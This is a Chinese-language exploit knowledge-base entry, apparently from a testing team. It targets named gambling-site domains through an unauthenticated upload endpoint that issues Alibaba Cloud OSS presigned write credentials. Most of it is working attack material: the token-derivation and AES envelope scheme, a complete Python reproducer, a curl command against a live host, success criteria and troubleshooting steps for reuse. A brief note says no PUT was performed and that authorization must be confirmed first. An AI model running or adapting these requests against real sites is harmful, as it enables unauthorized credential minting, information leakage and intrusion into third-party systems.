# 同族博彩站群 /hall/api/finance/upload/presigned/urls 零凭据签发阿里云 OSS v4 预签名写凭证

> 多租户实例（同一后端、同一判据）：
> - **siteCode 1386**：api_domain `a13g05s9.gbhhdjsym071508.cc` / 主站 146.103.79.17，CNY，bucket region cn-hongkong，2026-11-10，task#164·finding 1254。
> - **siteCode 2860**：`js.pk177.win` / 主站 pk177.win，PKR，bucket region ap-southeast-1，2026-11-11，task#194·finding 1839。
> - 同模板姊妹域（如 5r.game / siteCode 3120）未在本条验证，复用前先用 getSysInfo 确认 siteCode。
>
> 与 kb#3（WG-lobby）的关系：kb#3 是**带会话**调同端点 + 拿到凭证后 PUT 200 / ETag=内容 MD5，可作「凭证真实可写」的交叉证据；本条补的是 **前提削弱到零凭据** + **响应泄露 STS AccessKeyId 与 region** + **objectKey 由客户端声明 fileMD5 决定且零哈希校验**。

## 0. 一句话打法
删掉 `token` 头 → 用公开 guest token 派生 chipher 密钥 → POST 一个 fileInfos DTO → 200 `code:1` 且响应里带 `x-oss-credential=<AKID>/<date>/<region>/oss/aliyun_v4_request` 的 1 小时写凭证。

## 1. 前置条件
- 目标必须是同后端 `/hall/api` 网关域（响应带 `x-env-go-biz-*`）。主站前端域直打 `/hall/api/*` 多为 SPA 404 / 310B，是常见假阴性。
- **零账号、零 Cookie、零会话**；请求头 `token` **整字段删除**。
  - 填空值或随机假 token 会回 `410099 当前设备已被登出`（该 handler 不认 token，别画蛇添足）。
- 一个匿名公开下发的静态 guest token，**仅用于本地派生密钥、不参与鉴权**：
  `GET /hall/api/gohal/getSysInfo?siteCode=<n>&os_type=4` → `data.token`
  （2860 本次取到 `b2e3d672-…`，会轮换，现取勿抄）。
- python3 + pycryptodome；**必须直连**：`urllib.request.build_opener(urllib.request.ProxyHandler({}))` 或 `curl --noproxy '*'`。平台/本机 mitm 代理会导致 TLS 断、403/502（本类目标最常见假阴性）。
- 网关限速明显：串行 ≥2.7s 一发。

## 2. 信封与密钥
```
k1  = md5(token + md5(token))[2:18]        # token 取同 siteCode 的 getSysInfo
IV  = "5421698523412578"
算法 = AES-128-CBC / ZeroPadding（非 PKCS7）
body = base64(密文)；Content-Type: text/plain；头 x-data-mode: chipher
响应体同样 base64 + 同密钥解密，去掉尾部 \x00 得 JSON
会话态对照（非必需）：k2 = md5(session_key + UID)[:16]，头 x-data-mode: json_cipher
```

## 3. 请求头（两实例差异标在括号里）
```
siteCode: 2860            （1386 时为 1386）
domain:   pk177.win       （1386 时为主站域）
platformType: 5
currency: PKR             （1386 时为 CNY）
language: en-US
x-data-mode: chipher
Content-Type: text/plain
（token 头不出现；Origin/Referer/x-device/Web-Version 同族可带可不带）
```

## 4. 最小可复现脚本
```python
import base64, json, hashlib, urllib.request
from Crypto.Cipher import AES

API, SC, MAIN, CUR = "https://js.pk177.win", "2860", "pk177.win", "PKR"

def md5(s): return hashlib.md5(s.encode()).hexdigest()

opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连
req = urllib.request.Request(
    f"{API}/hall/api/gohal/getSysInfo?siteCode={SC}&os_type=4",
    headers={"siteCode": SC, "currency": CUR, "language": "en-US", "platformType": "5"})
token = json.loads(opener.open(req, timeout=20).read())["data"]["token"]

k1, IV = md5(token + md5(token))[2:18].encode(), b"5421698523412578"

def aes_enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * (-len(raw) % 16)                     # ZeroPadding
    return base64.b64encode(AES.new(k1, AES.MODE_CBC, IV).encrypt(raw)).decode()

body = aes_enc({"deviceFingerprint": "qa<pad>fp",
                "fileInfos": [{"fileName": "a.png", "fileSize": 75,
                               "fileType": "image/png",
                               "fileMD5": "1cc4f06194f58d2a676eba8496d9ee53"}]})

req = urllib.request.Request(
    f"{API}/hall/api/finance/upload/presigned/urls", data=body.encode(),
    headers={"siteCode": SC, "domain": MAIN, "platformType": "5", "currency": CUR,
             "x-data-mode": "chipher", "Content-Type": "text/plain"})   # 无 token 头
r = opener.open(req, timeout=20)
print(r.status, r.headers.get("x-env-go-biz-finance-center"))
pt = AES.new(k1, AES.MODE_CBC, IV).decrypt(base64.b64decode(r.read()))
print(pt.rstrip(b"\x00").decode())
```

curl 等价形态（体为上述 base64 密文，逐发落盘便于回放）：
```bash
curl -sk --noproxy '*' --http2 -X POST \
  'https://js.pk177.win/hall/api/finance/upload/presigned/urls' \
  -H 'siteCode: 2860' -H 'domain: pk177.win' -H 'platformType: 5' \
  -H 'currency: PKR' -H 'x-data-mode: chipher' -H 'Content-Type: text/plain' \
  --data-binary @body.b64 -D hdr.txt -o body.enc
```

## 5. 判据（四件套，缺一不可）
1. `200` + 响应头 `x-env-go-biz-finance-center: 0`（不是统一伪造的 200）。
2. 解密明文 `{"code":1,"msg":"返回成功","data":[{...}]}`。
3. `data[0].path` 形如
   `/external-upload/finance/upload/user-<主体>/<32hex>.png?x-oss-credential=<AccessKeyId>%2F<yyyymmdd>%2F<region>%2Foss%2Faliyun_v4_request&x-oss-date=<ts>&x-oss-expires=3600&x-oss-signature=<64hex>&x-oss-signature-version=OSS4-HMAC-SHA256`
   ⇒ 服务端以自带 STS 身份替**未认证请求**签发写凭证，并回吐 AccessKeyId 与 bucket region。
   2860 实测：region `ap-southeast-1`，`expires=3600`，AK 前缀 `LTAI5t5k…`（已脱敏）；签名每次调用不同，**勿抄历史值**。
4. `data[0].objectKey` = `external-upload/finance/upload/user-<主体>/<md5(声明的 fileMD5 字符串)>.<ext>`；
   `data[0].headers` 含 `x-oss-object-acl: private`、`x-oss-forbid-overwrite: true`、`Content-MD5`、`Content-Type`、`Cache-Control: max-age=86400`。

## 6. 决定性单变量（objectKey 客户端可控、服务端零哈希校验）
- 2860：`fileMD5=1cc4f06194f58d2a676eba8496d9ee53` → objectKey 文件名 `95776ff58dc9e1772b80bb75c914d83a` = `md5("1cc4f06194f58d2a676eba8496d9ee53")`（逐字符一致）。
- 把 `fileMD5` 换成 `00000000000000000000000000000000`，其余逐字节不变、仍零凭据：
  仍 `200 / 1088B / code:1`，objectKey 变为 `…/cd9e459ea708a948d5c2f5a6ca8838cf.png`，
  `md5("000…0") = cd9e459ea708a948d5c2f5a6ca8838cf`，`Content-MD5` 回显全零。
⇒ **objectKey = 固定前缀 + md5(客户端声明 fileMD5) + "." + 扩展名；服务端不校验真实内容哈希，对象名完全由客户端决定。**
`x-oss-forbid-overwrite: true` 使每个新 md5 都是新对象（不会覆盖他人已有对象），这是该缺陷当前唯一的实际约束。

## 7. 主体段由服务端派生（身份校验确实缺失）
| 调用态 | 响应体积 | objectKey 主体段 |
|---|---|---|
| 零凭据（token 头整字段删除） | 1088B | `user-761833602`（该租户固定 guest 主体） |
| 会话态（json_cipher，k2=md5(session_key+UID)[:16]） | 1109B | `user-134708330`（本账号 uid） |

两态均 `code:1`，唯一差异是路径主体段，且两个 id 都由服务端自动派生
⇒ handler 不校验调用方身份，只是给「当前主体」（未认证时退化为固定 guest）签发写凭证。

## 8. 阴性对照与边界（证明非通配、非任意文件写）
| 变体 | 结果 | 含义 |
|---|---|---|
| 同前缀随机 action `POST /hall/api/finance/upload/presigned/qaRnd<n>` | `404 / 9B "Not Found"`，**无任何 x-env-* 头** | 排除统一拦截层伪造 200 |
| `fileType: text/html`（fileName 同步 .html） | 2860：`200 / 76B {"errorCode":4105100,"code":100,"msg":"仅支持上传图片或视频，请重新提交"}`；1386：`200 / 108B` 同码 | MIME 白名单真实存在，仅 image/* 与 video/* |
| 缺 `fileSize` | `41050 参数错误：fileSize` | DTO 逐字段推进，证真进 handler |
| `fileName: "../../siteadmin/private/x.png"` | `code:1`，objectKey 仍锁在 `external-upload/finance/upload/user-<id>/` | 路径穿越被忽略，前缀锁定 |
| `fileName: "x.html"` + `fileType: image/png` | `code:1`，后缀取 `.png` | 后缀取 fileType，fileName 被忽略 |

结论约束：**仅图片/视频 MIME + 固定前缀 + 私有 ACL + 不可覆盖**，未升级为任意文件写或公有读。

## 9. 影响与红线
- 坐实：零凭据可**无限次**为未认证请求铸造 **1 小时有效**的阿里云 OSS v4 写凭证，并泄露 STS AccessKeyId 与 bucket region；写入位置固定在 guest 主体目录。
- 不构成：上分/出款/订单关联（本条不含资金语义）；也不构成任意文件上传/脚本落地。
- 本条按红线**未向任何第三方 OSS/STS 域发起 PUT/GET**，「凭证可实际写入」由同族 kb#3 的直证（PUT 200、ETag=内容 MD5）作交叉证据。
- 复用时只做「签发」判读即可闭环；若要 PUT，必须先确认授权范围与对象归属，且只写自建测试对象。

## 10. 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `404 / 9B`、无 x-env 头 | action 名错，或打成主站前端域；先用同前缀随机 action 做对照 |
| `410099 当前设备已被登出` | token 头被填了值（空/随机）；本 handler 不认 token，**整字段删除** |
| 解密乱码 / JSON 解析失败 | k1 派生错（token 必须取自**同 siteCode** 的 getSysInfo）；确认 ZeroPadding 而非 PKCS7 |
| `41050 参数错误：fileSize` | body 缺字段，逐字段补齐 fileInfos |
| `4105100 仅支持上传图片或视频` | fileType 不在白名单，用 image/png、image/jpeg、video/mp4 |
| `data:[]` | fileInfos 为空数组，至少给一条 |
| 403 / 502 / TLS EOF | 走了本机或平台代理；改 `ProxyHandler({})` / `--noproxy '*'` 直连 |
| 响应 200 但体积明显偏离 1088B | 大概率被前置 WAF/风控页替换，检查 x-env-* 头是否齐全 |